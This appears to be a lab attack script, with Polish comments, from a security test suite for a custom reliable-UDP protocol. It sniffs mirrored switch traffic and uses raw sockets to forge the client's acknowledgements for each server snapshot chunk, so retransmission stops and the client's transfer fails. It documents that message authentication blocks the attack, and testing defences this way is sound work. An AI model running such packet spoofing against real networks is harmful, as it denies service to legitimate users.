"""S3 - podszywanie się pod ACK odbiorcy RUDP (napastnik na ścieżce, widzi kopię ruchu z przełącznika).

Na każdy chunk snapshotu wysłany przez serwer napastnik od razu odsyła ACK z adresem IP i portem klienta
(gniazdo surowe, IP_HDRINCL). Kopia z portu mirror powstaje na wejściu do przełącznika, więc ACK napastnika
dociera do serwera także dla chunków, które potem giną na łączu do klienta. Serwer uznaje je za dostarczone
i przestaje retransmitować -> klient nigdy nie skompletuje snapshotu (porzucenie po SNAP_RX_TTL).
Z STONX_RUDP_AUTH napastnik nie zna klucza transferu (szedł w SNAPSHOT_REQ po TLS), więc ACK nie przejdzie.

  python attacks/ack_spoof.py --iface hA-eth0
"""
import argparse
import os
import socket
import struct

from common import SERVER_IP, Attack, protocol, security

ETH_P_ALL = 0x0003


def ip_udp(src, sport, dst, dport, payload):
    udp = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload   # suma UDP 0 = brak (IPv4)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), 0, 0x4000, 64, 17, 0,
                     socket.inet_aton(src), socket.inet_aton(dst))         # sumę IP uzupełnia jądro
    return ip + udp


class AckSpoofer(Attack):
    def __init__(self):
        super().__init__("ack_spoof")
        self.stats.update(chunks_seen=0, acks_spoofed=0, transfers_seen=0)
        self.seen = set()

    def run(self, iface):
        rx = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(ETH_P_ALL))
        rx.bind((iface, 0))
        rx.settimeout(0.5)
        tx = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        tx.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        while self.running:
            try:
                frame = rx.recv(65535)
            except socket.timeout:
                continue
            if len(frame) < 42 or frame[12:14] != b"\x08\x00" or frame[23] != 17:
                continue
            ip = frame[14:]
            ihl = (ip[0] & 0x0F) * 4
            src, dst = socket.inet_ntoa(ip[12:16]), socket.inet_ntoa(ip[16:20])
            if src != SERVER_IP:
                continue
            sport, dport = struct.unpack_from("!HH", ip, ihl)
            data = ip[ihl + 8:]
            if len(data) < 13 or data[0] != protocol.MSG_SNAP_DATA:
                continue
            tid, idx, total = protocol.SNAP_HDR.unpack_from(data, 5)
            self.inc("chunks_seen")
            if (dst, tid) not in self.seen:
                self.seen.add((dst, tid))
                self.inc("transfers_seen")
            mac = os.urandom(protocol.RUDP_MAC) if security.RUDP_AUTH else b""   # bez klucza można tylko zgadywać
            ack = protocol.pack_snap_ack(tid, idx, 0, mac)
            tx.sendto(ip_udp(dst, dport, SERVER_IP, sport, ack), (SERVER_IP, 0))
            self.inc("acks_spoofed")
        self.save()


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    AckSpoofer().run(ap.parse_args().iface)
